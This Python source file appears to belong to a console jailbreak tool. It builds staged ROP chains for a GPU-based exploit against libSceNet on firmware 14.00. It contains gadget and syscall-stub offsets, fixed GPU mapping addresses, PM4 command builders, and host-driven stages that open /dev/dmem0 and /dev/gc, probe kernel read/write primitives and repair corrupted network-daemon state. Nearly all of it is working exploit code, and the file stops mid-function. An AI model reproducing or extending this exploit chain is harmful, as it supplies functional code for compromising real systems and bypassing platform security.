"""Native libSceNet-side GPU exploit helpers (probe757 port scaffolding).

The initial smoke test checks the exact probe757 R1 primitive surface from
the root libSceNet ROP context without running the full 200+ round groom:
  - /dev/gc open + shm_open(SHM_ANON) + socketpair + /dev/zero
  - fixed-address GPU mappings (P, DST, CMD, SRC)
  - writev 576x16KiB PAT into shm, GPU PM4 copy P -> DST, readback
  - root /dev/dmem0 mmap probe
  - libkernel dlsym / LoadStartModule(libkernel_web) probe

Stages are host-driven like the JS poc_run rounds: each stage reports its
syscall results over the existing TCP connection and reloads the next
host-built ROP stage into an alternating buffer in the malloc'd arena.
"""
import os
import struct
import time

import rop as _r
from rop import Rop, wrap
import poc as _poc

# Fixed probe757 layout (14.00 GPU exploit constants)
P756_P = 0x605000000
P756_P2 = 0x606000000
P756_DST = 0x600010000
P756_CMD = 0x600000000
P756_SRC = 0x601A00000
P756_COPY = P756_SRC + 0x14000
P756_BIG_VA = 0x602000000
# PTE-page experiment (deterministic ARW candidate, no fd-table tail marker)
PTE_MAP_VA = 0x610000000
PTE_CHUNK_SIZE = 0x200000
PTE_CHUNKS = 255
PTE_MAP_LEN = 0x20000000
PTE_MARKER = 0xAA
LC_MEMSET_OFF = 0x14850
P756_PAGES = 576
P756_SZ = 0x4000
P756_VPLEN = P756_PAGES * P756_SZ          # 0x900000 (9 MiB)
P756_DST_LEN = 2 * P756_VPLEN              # 0x1200000 (18 MiB)
P756_SRC_LEN = 0x15000
P756_PAT = 0x4141414141414141
P756_SHMT = 0x202
P756_SHMBIG = 0x200000
P756_GC_SUBMIT = 0xC0108102
P756_PM4_BYTES = P756_PAGES * 0x1C         # 0x3f00
P756_JX_SIZE = 0x60000
P756_IB_DWORDS = P756_PAGES * 7

# Arena layout for smoke test
ARENA_SIZE = 0x80000
STAGE_A_OFF = 0x30000
STAGE_B_OFF = 0x50000
STAGE_SIZE = 0x10000
REPORT_OFF = 0xF800
# R11ca/cb/cc: on-boot settle antes del payload call (sysctl kern.proc list)
FULL_BOOT_PROCS = 76
KINFO_PROC_SIZE = 1096
# R11cb: estado full = daemons presentes en la lista COMPLETA de kinfo
# (el conteo solo dio falso positivo en moto-95: 76 transitorio -> 72 real).
# R11ce: SceVideoCore2K (76o proc) llega 5.8-7.3 s despues del estado 75 y
# no es necesario: moto-57 (75 procs, estos 4 marcadores, sin VideoCore2K)
# dio getAppStatus OK + HEN_LIVE.  Esperar VideoCore2K competia con la vida
# de pid 57 (7.3-10 s).  Gate = estos 4.
FULL_BOOT_MARKERS = frozenset({'fs_cleaner.elf', 'SceDiscordDaemon',
                               'SceVrTrackerDaemon', 'SceSystemLogger2'})
F_PROCLIST = 0x13000      # arena libre 0x13000..0x2FFFF (antes de STAGE_A)
PROCLIST_MAX = 0x1B000    # 100 kinfo_proc x 1096
PROCLIST_CHUNK = 0x8000
PAT_OFF = 0x2000
IOV_OFF = 0x6000
SV_OFF = 0x9000
IBREC_OFF = 0x9100
SUBMIT_OFF = 0x9110
TS_OFF = 0x9120
DOUT_OFF = 0x9400

MAGIC = 0x1122334455667788

# libkernel_sys 14.00 full syscall stubs (from galberik-userland/dump/libkernel_sys.sprx)
# Each stub does: mov rax,nr; mov r10,rcx; syscall; jb errno_path; ret
# -> returns -1 and sets errno on error, matching probe757's raw wrapper.
SYSCALL_STUBS = {
    3: 0x440, 4: 0x460, 5: 0x480, 6: 0x4A0, 20: 0x5C0,
    23: 0x620, 24: 0x640, 25: 0x660, 29: 0x6C0, 41: 0x800,
    43: 0x820, 47: 0x880, 54: 0x8E0, 66: 0x1D0, 74: 0xA00, 92: 0xB60,
    97: 0xBE0, 105: 0xCC0, 121: 0xDC0, 123: 0xE00, 124: 0xE20,
    135: 0xF40, 183: 0x1060, 189: 0x10A0, 194: 0x1120,
    195: 0x1140, 202: 0x1180, 203: 0x11A0,
    240: 0x1320, 477: 0x1FC0, 478: 0x1FE0, 480: 0x2020,
    482: 0x2060, 533: 0x2380, 534: 0x23A0, 649: 0x3040,
    687: 0x3500,
}

# libkernel_sys 14.00 exported libkernel symbol offsets for elfldr relocation
P756_SYMS_SYS = {
    '__error': 0x3B20, 'close': 0xE8E0, 'execve': 0x960,
    'getpid': 0x5C0, 'kevent': 0x18C0, 'kill': 0x7C0,
    'kqueue': 0x18A0, 'open': 0xECC0, 'recv': 0x13380,
    'rfork_thread': 0x1F0, 'sceKernelSendNotificationRequest': 0x1CCA0,
    'sysctl': 0x12090, 'waitpid': 0xF500,
}
P756_SYMS_LC = {
    'free': 0x4EF0, 'malloc': 0x4EE0, 'memcpy': 0x3E80,
    'memset': 0x14850, 'printf': 0x14720, 'puts': 0x43250,
    'realloc': 0x4F10, 'strcmp': 0x42930, 'strerror': 0x7B5A0,
    'strlen': 0x4800, 'vsnprintf': 0x5FB60,
}
# libSceLibcInternal 14.00 tiny gadgets for setting/clearing syscall arg6 (r9).
#   0xD37FC: or r9d, r10d; shl rsi,0x20; or rax,r9; add rax,rsi; ret
#   0xD466 : add r9, [rdi]; mov byte [rbx+0x1f],0; pop rbx; pop r14; pop rbp; ret
LC_OR_R9_R10 = 0xD37FC
LC_ADD_R9_PTR = 0xD466


def _store_rax(r, addr):
    r.pop_rdi(addr)
    r.store()


def _syscall(r, nr, a1=0, a2=0, a3=0, a4=None, a5=None, out=None):
    """Call libkernel_sys full syscall stub (error -> -1, errno set).

    a6 (R9) is left untouched; all mmaps in this exploit use offset 0 and R9
    stays 0 through our gadget/helper set.  We avoid libc functions that would
    clobber R9 between start and mmaps.
    """
    stub = SYSCALL_STUBS.get(nr)
    r.align()
    if a5 is not None:
        r.set_r8(a5)
    if stub is None:
        r.pop_rax(nr)
    r.pop_rdi(a1)
    r.pop_rsi(a2)
    r.pop_rdx(a3)
    if a4 is not None:
        r.pop_rcx(a4)
    if stub is not None:
        r.qw(r.LK_base + stub)
    else:
        r.qw(r.LK_base + _r.LK['clean_syscall'])
    if out is not None:
        _store_rax(r, out)


def _syscall_addr_slot(r, nr, a1, a2=0, a3=0, a4=None, a5=None):
    """Emit syscall where one arg is a placeholder address literal.

    Returns the literal-slot offset (relative to chain) for a1 if a1 is None,
    else use `_syscall_slot` below.  Kept simple for path pointers.
    """
    raise NotImplementedError


def _open_placeholder(r, path_slot_consumer, flags, out):
    """open(path, flags, 0). Calls path_slot_consumer(slot_off) with the
    RDI literal slot to patch after data is placed."""
    r.align()
    pslot = r.pos() + 8
    r.pop_rdi(0)
    path_slot_consumer(pslot)
    r.pop_rsi(flags)
    r.pop_rdx(0)
    r.qw(r.LK_base + SYSCALL_STUBS[5])
    _store_rax(r, out)


def _recv_into(r, conn_fd_loc, dest, length, out=None, pre_sleep_us=0):
    """recvfrom(conn_fd, dest, length, MSG_WAITALL, NULL, NULL) using the
    dynamically-stored accepted TCP fd.  Also verifies the received length."""
    if pre_sleep_us:
        r.sleep(pre_sleep_us)
    r.align()
    mcpy_dst = r.pos() + 8
    r.set_args(0, conn_fd_loc, 8)
    r.call_n(_r.N_PLT_MEMCPY)

    r.align()
    r.set_r8(0)
    fd_slot = r.pos() + 8
    r.pop_rdi(0)
    r.pop_rsi(dest)
    r.pop_rdx(length)
    r.pop_rcx(0x40)  # MSG_WAITALL
    r.qw(r.LK_base + SYSCALL_STUBS[29])
    if out is not None:
        _store_rax(r, out)
    r.set(mcpy_dst, r.addr(fd_slot))


def _write_addr(r, conn_fd_loc, src_addr, length):
    """write(conn_fd, src_addr, length) using the maintained tcp_send helper,
    patching its RSI literal to an absolute process address."""
    slot = r.tcp_send(length)
    r.set(slot, src_addr)


def _finish_stage(r, stage_addr, next_addr, conn_fd_loc, report_len,
                  extra_writes=()):
    """Send report, then any direct memory blobs, then reload next stage."""
    slot = r.tcp_send(report_len)
    r.set(slot, stage_addr + REPORT_OFF)
    for addr, length in extra_writes:
        _write_addr(r, conn_fd_loc, addr, length)
    r.reload_loop(next_addr, size=STAGE_SIZE, conn_fd_loc=conn_fd_loc)


def build_gpu_init_rop(N, LC, LK, BUF, conn_fd_loc):
    """Outer stage loaded in BUF (<=0x1000).  Repair libSceNet state, malloc
    arena, report [magic, arena, stageA], then dynamic-loaded stage A."""
    r = Rop(N, LC, LK, BUF + 0x50, conn_fd_loc=conn_fd_loc)

    def align_even():
        if (r.pos() // 8) % 2 == 1:
            r.nop()

    # Same compact repair as the successful adaptive browser chain: zero the
    # DHCPv6/session block, BSS unlink artifacts, restore data_start.  Without
    # this the console dies several seconds after the exploit.
    align_even()
    r.pop_rdi(N + _r.N_OFF_TMR6)
    r.pop_rsi(0)
    r.pop_rdx(0x20)
    r.qw(LC + _r._lc['memset_entry'])
    r.pop_rax(N + _r.N_BUF_RECV)
    r.pop_rdi(N + _r.N_DATA_START); r.store()
    r.repair_sync_compact(align_even)

    # R11aj: TCP_NODELAY en el socket TCP aceptado (fd guardado en
    # [conn_fd_loc]) para eliminar los stalls Nagle+delayed-ACK (~50-60 ms
    # medidos en el host: R0->sv 52-58 ms, 0x58->mmapP 44 ms) que alargan la
    # cadena y ensucian los timestamps. La fd se carga en runtime y se
    # auto-parchea el operando del pop_rdi que la consume. rv se ignora.
    r.pop_rdi(conn_fd_loc)
    r.qw(LC + _r.LC_LOAD_RDI)            # rax = accepted fd
    r.pop_rdi(0)                          # operand patched -> &fd_operand
    fd_store_operand = r.pos() - 8
    r.store()                             # *(&fd_operand) = rax (fd)
    r.align()
    r.set_r8(4)                           # optlen = 4 (does not clobber rsi/rdx)
    fd_operand = r.pos() + 8
    r.pop_rdi(0)                          # fd (patched by the store above)
    r.pop_rsi(6)                          # IPPROTO_TCP
    r.pop_rdx(1)                          # TCP_NODELAY
    r.pop_rcx(0)                          # optval = &one (patched below)
    one_rcx_operand = r.pos() - 8
    r.qw(r.LK_base + SYSCALL_STUBS[105])  # setsockopt(fd, 6, 1, &1, 4)
    r.set(fd_store_operand, r.addr(fd_operand))

    r.align()
    r.pop_rdi(ARENA_SIZE)
    r.qw(LC + 0x4ee0)  # libSceLibcInternal malloc
    arena_store = r.pos() + 8
    r.pop_rdi(0)
    r.store()

    r.pop_rdi(STAGE_A_OFF)
    r.qw(LC + _r.LC_ADD_RAX_RDI)
    stage_store = r.pos() + 8
    r.pop_rdi(0)
    r.store()

    buf_report = r.tcp_send(0x18)
    ptr_arg_slot = _emit_reload_dynamic(r, STAGE_SIZE, conn_fd_loc)

    rep_off = r.zeros(0x18)
    # R11ak: optval (dword 1) en el area de DATOS al final de la cadena
    # (antes estaba inline tras el stub setsockopt y el `ret` saltaba a 1).
    one_off = r.zeros(8)
    r.set(one_off, 1)
    r.set(one_rcx_operand, r.addr(one_off))
    r.set(rep_off + 0x00, MAGIC)
    r.set(arena_store, r.addr(rep_off + 0x08))
    r.set(stage_store, r.addr(rep_off + 0x10))
    r.set(buf_report, r.addr(rep_off))
    r.set(ptr_arg_slot, r.addr(rep_off + 0x10))
    out = wrap(r.build(), BUF)
    assert len(out) <= 0x704, f'gpu init too large: {len(out):#x}'
    return out


def _emit_reload_dynamic(r, size, conn_fd_loc):
    """Local copy of exploit.emit_reload_dynamic (avoids circular import)."""
    ptr_arg_slot = r.target()
    r.pop_rdi(0)
    r.qw(r.LC + _r.LC_LOAD_RDI)

    st_rsi_addr = r.target()
    r.pop_rdi(0)
    r.store()
    st_piv_addr = r.target()
    r.pop_rdi(0)
    r.store()

    r.align()
    mcpy_dst = r.pos() + 8
    r.set_args(0, conn_fd_loc, 8)
    r.call_n(_r.N_PLT_MEMCPY)

    r.align()
    r.set_r8(0)
    r.pop_rax(0x1D)
    rd_fd = r.target()
    r.pop_rdi(0)
    rsi_recv = r.pos() + 8
    r.pop_rsi(0)
    r.pop_rdx(size)
    r.pop_rcx(0x40)
    r.qw(r.LK_base + _r.LK['clean_syscall'])

    pivot_slot = r.pos() + 8
    r.pop_rdi(0)
    r.pivot()

    r.set(mcpy_dst, r.addr(rd_fd))
    r.set(st_rsi_addr, r.addr(rsi_recv))
    r.set(st_piv_addr, r.addr(pivot_slot))
    r._has_ending = True
    return ptr_arg_slot


def build_smoke_setup_stage(N, LC, LK, stage_addr, next_addr,
                            conn_fd_loc, arena):
    """Receive PAT+IOV, open /dev/gc, shms, /dev/zero, socketpair.
    Report 9 qwords then 8-byte sv[] blob."""
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)
    rep = stage_addr + REPORT_OFF

    # Payload order: PAT page, then 576-entry iovec table.
    _recv_into(r, conn_fd_loc, arena + PAT_OFF, P756_SZ, out=rep + 0x38)
    _recv_into(r, conn_fd_loc, arena + IOV_OFF, P756_PAGES * 0x10,
               out=rep + 0x40)

    path_slots = []

    def mkpath(pslot):
        path_slots.append(pslot)

    _open_placeholder(r, mkpath, 2, rep + 0x00)       # /dev/dmem0 O_RDWR
    _open_placeholder(r, mkpath, 2, rep + 0x08)       # /dev/gc O_RDWR
    _syscall(r, 482, 1, P756_SHMT | P756_SHMBIG, 0x180, out=rep + 0x10)
    _syscall(r, 482, 1, P756_SHMT | P756_SHMBIG, 0x180, out=rep + 0x18)
    _syscall(r, 482, 1, P756_SHMT, 0x180, out=rep + 0x20)
    _open_placeholder(r, mkpath, 0, rep + 0x28)       # /dev/zero O_RDONLY
    _syscall(r, 135, 1, 1, 0, a4=arena + SV_OFF, out=rep + 0x30)

    _finish_stage(r, stage_addr, next_addr, conn_fd_loc, 0x48,
                  extra_writes=[(arena + SV_OFF, 8)])

    paths = [b'/dev/dmem0\x00', b'/dev/gc\x00', b'/dev/zero\x00']
    for pslot, p in zip(path_slots, paths):
        off = r.place(p)
        r.set(pslot, r.addr(off))
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'smoke setup too large: {len(out):#x}'
    return out


def build_smoke_map_stage(N, LC, LK, stage_addr, next_addr,
                          conn_fd_loc, arena, fds):
    """Map dmem0 + P/DST/CMD/SRC, truncate/writev PAT, mlock, zero buffers.
    Report 16 qwords."""
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)
    rep = stage_addr + REPORT_OFF

    dmem_fd = fds['dmem']
    gc_fd = fds['gc']
    shm_fd = fds['shm']
    shm2_fd = fds['shm2']
    xfer_fd = fds['xfer']
    zero_fd = fds['zero']

    # report layout:
    # 0 dmem_ptr, 1 trunc_shm, 2 writev, 3 trunc_xfer, 4 write_xfer,
    # 5 seek_xfer, 6 trunc_shm2, 7 mmP, 8 mmDST, 9 mmCMD, 10 mmSRC,
    # 11 zeroDST, 12 zeroCMD, 13 zeroSRC, 14 zeroCOPY, 15 mlockP
    _syscall(r, 477, 0, 0x4000, 3, a4=1, a5=dmem_fd, out=rep + 0x00)

    _syscall(r, 480, shm_fd, P756_VPLEN, out=rep + 0x08)
    _syscall(r, 121, shm_fd, arena + IOV_OFF, P756_PAGES, out=rep + 0x10)
    _syscall(r, 480, xfer_fd, P756_SZ, out=rep + 0x18)
    _syscall(r, 4, xfer_fd, arena + PAT_OFF, P756_SZ, out=rep + 0x20)
    _syscall(r, 478, xfer_fd, 0, 0, out=rep + 0x28)
    _syscall(r, 480, shm2_fd, P756_VPLEN, out=rep + 0x30)

    _syscall(r, 477, P756_P, P756_VPLEN, 0x11, a4=0x12, a5=shm_fd,
             out=rep + 0x38)
    _syscall(r, 477, P756_DST, P756_DST_LEN, 0x33, a4=0x1012,
             a5=0xFFFFFFFFFFFFFFFF, out=rep + 0x40)
    _syscall(r, 477, P756_CMD, P756_SZ, 0x13, a4=0x1012,
             a5=0xFFFFFFFFFFFFFFFF, out=rep + 0x48)
    _syscall(r, 477, P756_SRC, P756_SRC_LEN, 0x33, a4=0x1012,
             a5=0xFFFFFFFFFFFFFFFF, out=rep + 0x50)

    _syscall(r, 3, zero_fd, P756_DST, P756_DST_LEN, out=rep + 0x58)
    _syscall(r, 3, zero_fd, P756_CMD, P756_SZ, out=rep + 0x60)
    _syscall(r, 3, zero_fd, P756_SRC, P756_SZ, out=rep + 0x68)
    _syscall(r, 3, zero_fd, P756_COPY, 0x1000, out=rep + 0x70)
    _syscall(r, 203, P756_P, P756_VPLEN, out=rep + 0x78)

    _finish_stage(r, stage_addr, next_addr, conn_fd_loc, 0x80)
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'smoke map too large: {len(out):#x}'
    return out


def build_smoke_submit_stage(N, LC, LK, stage_addr, next_addr,
                             conn_fd_loc, arena, gc_fd, dmem_ptr=None):
    """Receive 576-entry PM4 read command into P756_CMD, report, submit GPU
    ioctl, report, sleep 50ms, report, then send DST blobs."""
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)
    rep = stage_addr + REPORT_OFF

    def send_u64(addr):
        slot = r.tcp_send(8)
        r.set(slot, addr)

    _recv_into(r, conn_fd_loc, P756_CMD, P756_PM4_BYTES, out=rep + 0x00)
    send_u64(rep + 0x00)

    r.pop_rax(54)
    r.pop_rdi(gc_fd)
    r.pop_rsi(P756_GC_SUBMIT)
    r.pop_rdx(0)
    # pop_rdx emitted gadget + literal; literal is the last 8 bytes.
    sub_literal = r.pos() - 8
    r.qw(r.LK_base + _r.LK['clean_syscall'])
    _store_rax(r, rep + 0x08)
    send_u64(rep + 0x08)

    r.pop_rax(240)
    ts_slot = r.pos() + 8  # rdi literal of pop_rdi below
    r.pop_rdi(0)
    r.pop_rsi(0)
    r.qw(r.LK_base + _r.LK['clean_syscall'])
    _store_rax(r, rep + 0x10)
    send_u64(rep + 0x10)

    extra = [
        (P756_DST, 0x40),
        (P756_DST + (P756_PAGES - 1) * P756_SZ, 0x40),
    ]
    if dmem_ptr not in (None, 0xFFFFFFFFFFFFFFFF):
        extra.append((dmem_ptr, 0x10))
    _finish_stage(r, stage_addr, next_addr, conn_fd_loc, 0,
                  extra_writes=extra)

    ib_off = r.zeros(16)
    sub_off = r.zeros(16)
    ts_off = r.zeros(16)
    cmd = P756_CMD
    r.set(ib_off + 0x00,
          0xC0023F00 | ((cmd & 0xFFFFFFFF) << 32))
    r.set(ib_off + 0x08,
          ((cmd >> 32) & 0xFFFFFFFF) | ((P756_IB_DWORDS & 0xFFFFFFFF) << 32))
    r.set(sub_off + 0x00, 1 << 32)
    r.set(sub_off + 0x08, r.addr(ib_off))
    r.set(ts_off + 0x00, 0)
    r.set(ts_off + 0x08, 50_000_000)
    r.set(sub_literal, r.addr(sub_off))
    r.set(ts_slot, r.addr(ts_off))

    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'smoke submit too large: {len(out):#x}'
    return out


def build_smoke_loadmod_stage(N, LC, LK, stage_addr, next_addr,
                              conn_fd_loc):
    """Call LoadStartModule("libkernel_web.sprx", 0,0,0,0), report ret."""
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)
    rep = stage_addr + REPORT_OFF
    r.align()
    r.set_r8(0)
    lslot = r.pos() + 8
    r.pop_rdi(0)
    r.pop_rsi(0)
    r.pop_rdx(0)
    r.pop_rcx(0)
    r.qw(r.LK_base + _r.LK['load_start_module'])
    _store_rax(r, rep)
    _finish_stage(r, stage_addr, next_addr, conn_fd_loc, 8)
    path_off = r.place(b'libkernel_web.sprx\x00')
    r.set(lslot, r.addr(path_off))
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'smoke loadmod too large: {len(out):#x}'
    return out


def build_smoke_dlsym_stage(N, LC, LK, stage_addr, next_addr,
                            conn_fd_loc, arena, handle):
    """Probe libkernel dlsym(handle, name, out) for 24-ELF symbols.

    After each call, send 16 bytes: [dlsym_ret, *out].  This lets the host see
    exactly which symbol/call fails even if the stage crashes.
    """
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)
    rep = stage_addr + REPORT_OFF
    outs = arena + DOUT_OFF
    names = [b'sceKernelDlsym\x00', b'getpid\x00', b'malloc\x00',
             b'strerror\x00', b'__error\x00',
             b'sceKernelSendNotificationRequest\x00',
             b'open\x00', b'close\x00', b'memcpy\x00']
    name_slots = []
    for i, name in enumerate(names):
        out_addr = outs + i * 8
        r.align()
        r.set_r8(0)
        r.pop_rdi(handle)
        nslot = r.pos() + 8
        r.pop_rsi(0)
        name_slots.append(nslot)
        r.pop_rdx(out_addr)
        r.call_lk('kernel_dlsym')
        _store_rax(r, rep)
        s1 = r.tcp_send(8); r.set(s1, rep)
        s2 = r.tcp_send(8); r.set(s2, out_addr)
    r.reload_loop(next_addr, size=STAGE_SIZE, conn_fd_loc=conn_fd_loc)
    for nslot, name in zip(name_slots, names):
        off = r.place(name)
        r.set(nslot, r.addr(off))
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'smoke dlsym too large: {len(out):#x}'
    return out


def build_gpu_halt_stage(N, LC, LK, stage_addr):
    r = Rop(N, LC, LK, stage_addr + 0x50)
    r.halt()
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'halt stage too large: {len(out):#x}'
    return out


def build_gpu_restart_eventloop_stage(N, LC, LK, stage_addr, conn_fd_loc=None):
    """R11ck-14: clean SceNetAddrconfig6 breaker re-init after closing old fds.

    R11ck-13 called 0x20560 full init without closing the boot fds that the
    narrow repair preserved.  0x20560 opens a new UDP socket and binds it to
    [::]:0x222 (DHCPv6 port 546: 0x42e0->0x7630->plt_bind 0x314f0), while the
    old boot socket at 0x65248 is still open and bound to 546 -> bind fails
    with EADDRINUSE and 0x20560 takes its error path (0x2097a..0x209c6):
    frees 0x65260, closes the new fds, zeroes 0x65218..0x6526f and returns.
    That left 0x65270/80/84 intact, session N+0x4a4f0 not freed, sync flag=1
    (all observed in posttest-146 dump).  Fix: close the 3 old boot fds
    (0x65248/4c/50, values loaded at runtime before 0x20560 overwrites the
    slots), then signal sync idx3, clear flag 0x65268, and call
    0x20560(edi=-1, rsi=rdx=0, ecx=0x1000, r8d=0x2bc).  On success it opens
    new fds, allocates 0x65260, creates a fresh 0x214d0 thread, sets bit0 and
    returns via 0x20bdd; session list 0x65218/0x65220 and session 0x4a4f0 are
    preserved (same as clean boot).  Finally send 0x28 bytes from 0x65248 as
    an ack (fds/tid/buf/flags) and halt the old ROP thread.
    """
    r = Rop(N, LC, LK, stage_addr + 0x50, conn_fd_loc=conn_fd_loc)

    def align_even():
        if (r.pos() // 8) % 2 == 1:
            r.nop()

    # R11ck-15: instrumented ack buffer placed after halt() (0x80 bytes).
    pending = []
    def save_rax(field):
        r.pop_rdi(0)                    # patched -> &ack[field]
        slot = r.pos() - 8
        r.store()                       # *(&ack[field]) = rax
        pending.append((slot, field))

    def read_save(addr, field):
        r.pop_rdi(addr)
        r.qw(LC + _r.LC_LOAD_RDI)       # rax = qword [addr]
        save_rax(field)

    # R11ck-15: close old boot fds BEFORE 0x20560 reopens/binds them.
    # Mirror the library's own cleanup (0x20560 error path / 0x20c30):
    # sockets 0x65248/4c via 0x44A0 (sceNetSocketClose), epoll fd 0x65250
    # via 0x44E0 (raw close).  Ack: pre values, close returns, 0x20560 ret
    # and post state.  Re-load [slot] after read_save (store may clobber rax).
    def close_slot(slot, close_fn, pre_field, ret_field):
        read_save(N + slot, pre_field)
        r.pop_rdi(N + slot)
        r.qw(LC + _r.LC_LOAD_RDI)       # rax = qword [slot] (low dword = fd)
        r.pop_rdi(0)                    # patched -> &fd_operand
        fd_store_operand = r.pos() - 8
        r.store()                       # *(&fd_operand) = rax
        r.align()
        fd_operand = r.pos() + 8
        r.pop_rdi(0)                    # patched with runtime fd
        r.qw(close_fn)                  # close wrapper (edi=low32)
        r.set(fd_store_operand, r.addr(fd_operand))
        save_rax(ret_field)             # close return value (eax)

    close_slot(0x65248, N + 0x44A0, 0x00, 0x18)
    close_slot(0x6524C, N + 0x44A0, 0x08, 0x20)
    close_slot(0x65250, N + 0x44E0, 0x10, 0x28)

    # Ensure 0x20560's initial sync wait returns (signal idx3).
    align_even()
    r.pop_rdi(N + 0x64128)
    r.pop_rsi(1)
    r.qw(N + 0x1DD0)

    # Clear 0x65268 bit0 (and stale flag bits) so 0x20560 performs full init.
    r.pop_rax(0)
    r.pop_rdi(N + 0x65268)
    r.store()

    align_even()
    r.set_r8(0x2BC)                 # r8d saved to 0x65280 (original value)
    r.pop_rdi(0xFFFFFFFF)           # edi=-1: init resources, skip session add
    r.pop_rsi(0)
    r.pop_rdx(0)
    r.pop_rcx(0x1000)               # ecx saved to 0x65284 (original value)
    r.qw(N + 0x20560)               # full Addrconfig6 resource/thread init
    save_rax(0x30)                  # 0x20560 return code

    # Post state (R11ck-15): fds, tid, buffer, flags, sync, session list, start.
    for addr, field in ((0x65248, 0x38), (0x65250, 0x40), (0x65258, 0x48),
                        (0x65260, 0x50), (0x65268, 0x58), (0x64138, 0x60),
                        (0x65218, 0x68), (0x65220, 0x70), (0x65270, 0x78)):
        read_save(N + addr, field)

    # R11ck-15 probes: call the first 3 init primitives directly and record
    # returns, to separate steps 1-3 failures (0x20560 returns 0x80411506
    # without setting r13d for them) from later bind/setsockopt/thread errors.
    # Leaked probe fds are harmless (unbound, no port 546; stage then halts).
    r.align()
    r.pop_rdi(N + 0x3D002)          # "SceNetAddrConfig6"
    r.pop_rsi(0x1C)                 # AF_INET6
    r.pop_rdx(2)                    # SOCK_DGRAM
    r.pop_rcx(0)
    r.qw(N + 0x4220)                # probe socket DGRAM
    save_rax(0x80)
    r.align()
    r.pop_rdi(N + 0x3B3D7)          # "SceNetAddrConfig6Icmp"
    r.pop_rsi(0x1C)                 # AF_INET6
    r.pop_rdx(3)                    # SOCK_RAW
    r.pop_rcx(0x3A)                 # IPPROTO_ICMPV6
    r.qw(N + 0x4220)                # probe socket RAW/ICMPv6
    save_rax(0x88)
    r.align()
    r.pop_rdi(N + 0x3D002)          # "SceNetAddrConfig6"
    r.pop_rsi(0)                    # flags=0 (sceNetEpollCreate-like)
    r.qw(N + 0x44B0)                # probe epoll create
    save_rax(0x90)

    if r.conn_fd_loc is not None:
        ack_send = r.tcp_send(0xA0)     # patched to &ack after data placement
    else:
        ack_send = None
    r.halt()
    rep_off = r.zeros(0xA0)
    for slot, field in pending:
        r.set(slot, r.addr(rep_off + field))
    if ack_send is not None:
        r.set(ack_send, r.addr(rep_off))
    out = wrap(r.build(), stage_addr)
    assert len(out) <= REPORT_OFF, f'restart stage too large: {len(out):#x}'
    return out

def _send_eventloop_restart(conn, p, N, LC, LK, label='grow full'):
    """Send the R11ck-15 event-loop re-init stage and log its 0x80B ack."""
    try:
        which = p.cur_stage
        sa = p.stage_addr(which)
        st = build_gpu_restart_eventloop_stage(N, LC, LK, sa, p.conn_fd_loc)
        conn.sendall(st.ljust(STAGE_SIZE, b'\x00'))
        print(f'    {label}: event-loop restart stage sent')
        rep = p.recv_n(0xA0, 4)
        if len(rep) == 0xA0:
            q = struct.unpack('<20Q', rep)
            pre0, pre1, pre2, c0, c1, c2, r20560 = q[:7]
            post = q[7:]
            fd0 = post[0] & 0xFFFFFFFF
            fd1 = post[0] >> 32
            fd2 = post[1] & 0xFFFFFFFF
            tid, buf, flags, sync = post[2], post[3], post[4] & 0xFFFFFFFF, post[5]
            head, tail, start = post[6], post[7], post[8]
            pd, pr, pe = q[16], q[17], q[18]
            ok = (fd0 > 0 and fd1 > 0 and fd2 > 0 and tid != 0 and
                  buf != 0 and (flags & 1))
            print(f'    {label}: event-loop restart ack pre=({pre0:#x},{pre1:#x},'
                  f'{pre2:#x}) close=({c0:#x},{c1:#x},{c2:#x}) '
                  f'ret={r20560:#x} fd=({fd0},{fd1},{fd2}) tid=0x{tid:x} '
                  f'buf=0x{buf:x} flags={flags:#x} sync={sync} '
                  f'head=0x{head:x} tail=0x{tail:x} start=0x{start:x} '
                  f'probe=(dgram:{pd:#x} raw:{pr:#x} epoll:{pe:#x}) '
                  f'{"OK" if ok else "FAIL"}')
        else:
            print(f'    {label}: event-loop restart ack missing ({len(rep)}B)')
        return True
    except Exception as e:
        print(f'    {label}: event-loop restart failed: {e}')
        return False


def make_pat():
    return b'\x41' * P756_SZ


def make_iov(pat_addr):
    return b''.join(struct.pack('<QQ', pat_addr, P756_SZ)
                    for _ in range(P756_PAGES))


def make_pm4_write(src, dst, size=P756_SZ):
    b = bytearray(0x1C)
    struct.pack_into('<7I', b, 0,
                     0xC0055002, 0x8C00C000,
                     src & 0xFFFFFFFF, (src >> 32) & 0xFFFFFFFF,
                     dst & 0xFFFFFFFF, (dst >> 32) & 0xFFFFFFFF, size)
    return bytes(b)


def make_pm4_read(src_base, dst_base, pages=P756_PAGES, size=P756_SZ):
    b = bytearray(pages * 0x1C)
    for i in range(pages):
        src = src_base + i * size
        dst = dst_base + i * size
        struct.pack_into('<7I', b, i * 0x1C,
                         0xC0055002, 0x8C00C000,
                         src & 0xFFFFFFFF, (src >> 32) & 0xFFFFFFFF,
                         dst & 0xFFFFFFFF, (dst >> 32) & 0xFFFFFFFF,
                         size)
    return bytes(b)


def _u64(b, off):
    return struct.unpack_from('<Q', b, off)[0]


def _s64(v):
    return v if v < (1 << 63) else v - (1 << 64)


def run_smoke(conn, N, LC, LK, BUF_ADDR, recv_n):
    conn_fd_loc = BUF_ADDR + 0x1000

    # 1. Outer stage in libSceNet BUF: malloc arena, report, wait stage A.
    init_stage = build_gpu_init_rop(N, LC, LK, BUF_ADDR, conn_fd_loc)
    print(f'    smoke: sending init stage ({len(init_stage)}B)')
    conn.sendall(init_stage)
    rep = recv_n(0x18, 10)
    if len(rep) != 0x18:
        print(f'    No gpu-init report ({len(rep)}B): {rep.hex()}')
        return
    magic, arena, stage_a = struct.unpack('<3Q', rep)
    print(f'    gpu-init magic=0x{magic:x} arena=0x{arena:x} stageA=0x{stage_a:x}')
    if magic != MAGIC or not arena or stage_a != arena + STAGE_A_OFF:
